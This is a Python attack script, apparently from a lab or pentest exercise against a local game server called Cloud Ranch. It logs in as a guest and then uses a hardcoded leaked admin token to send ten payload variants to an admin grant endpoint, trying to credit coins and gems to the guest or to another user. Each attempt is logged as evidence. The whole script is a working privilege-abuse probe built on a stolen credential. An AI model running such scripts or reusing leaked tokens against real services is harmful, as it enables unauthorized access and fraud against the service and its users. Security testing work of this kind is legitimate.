#!/usr/bin/env python3
"""Cloud Ranch admin-grant payload discovery with the leaked admin token."""
import urllib.request, urllib.error, http.cookiejar, json, time

BASE = "http://127.0.0.1:8791"
LOG = open("evidence/13_admin_grant_tests.log", "a")
ADMIN_TOKEN = "cr_admin_7d1e9b3a5c2f"

def log(line=""):
    print(line); LOG.write(line + "\n"); LOG.flush()

cj = http.cookiejar.CookieJar()
op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))

def call(method, path, body=None, label="", headers=None, opener=None):
    data = json.dumps(body).encode() if body is not None else None
    h = {"Content-Type": "application/json"} if data is not None else {}
    if headers: h.update(headers)
    req = urllib.request.Request(BASE + path, data=data, method=method, headers=h)
    try:
        r = (opener or op).open(req); status, text = r.status, r.read().decode()
    except urllib.error.HTTPError as e:
        status, text = e.code, e.read().decode()
    log(f"\n### {label}\n{method} {BASE}{path}")
    if headers: log("HEADERS: " + json.dumps(headers))
    if body is not None: log("PAYLOAD: " + json.dumps(body, ensure_ascii=False))
    log(f"STATUS: {status}\nRESPONSE: {text}")
    return status, text

def state(label):
    st, t = call("GET", "/api/state", None, label)
    log("STATE: " + t)

log("=" * 70)
log(f"ADMIN GRANT PROBE 2 started_at={time.time()}")
st, t = call("POST", "/api/login", {"guest": True}, "login guest")
user = json.loads(t)["user"]
log("guest user = " + user)
state("baseline state")

H = {"X-Admin-Token": ADMIN_TOKEN}
variants = [
    ({"username": user, "coins": 1111, "gems": 11}, "V1 username=guest"),
    ({"name": user, "coins": 2222, "gems": 22}, "V2 name=guest"),
    ({"player": user, "coins": 3333, "gems": 33}, "V3 player=guest"),
    ({"target": user, "coins": 4444, "gems": 44}, "V4 target=guest"),
    ({"target_user": user, "coins": 5555, "gems": 55}, "V5 target_user=guest"),
    ({"to": user, "coins": 6666, "gems": 66}, "V6 to=guest"),
    ({"user": "farmer", "coins": 7777, "gems": 77}, "V7 user=farmer"),
    ({"username": "farmer", "coins": 8888, "gems": 88}, "V8 username=farmer"),
    ({"name": "farmer", "coins": 9999, "gems": 99}, "V9 name=farmer"),
    ({}, "V10 empty payload"),
]
for body, label in variants:
    call("POST", "/api/admin/grant", body, label, headers=H)
    state("state after " + label)
log("\nDONE")
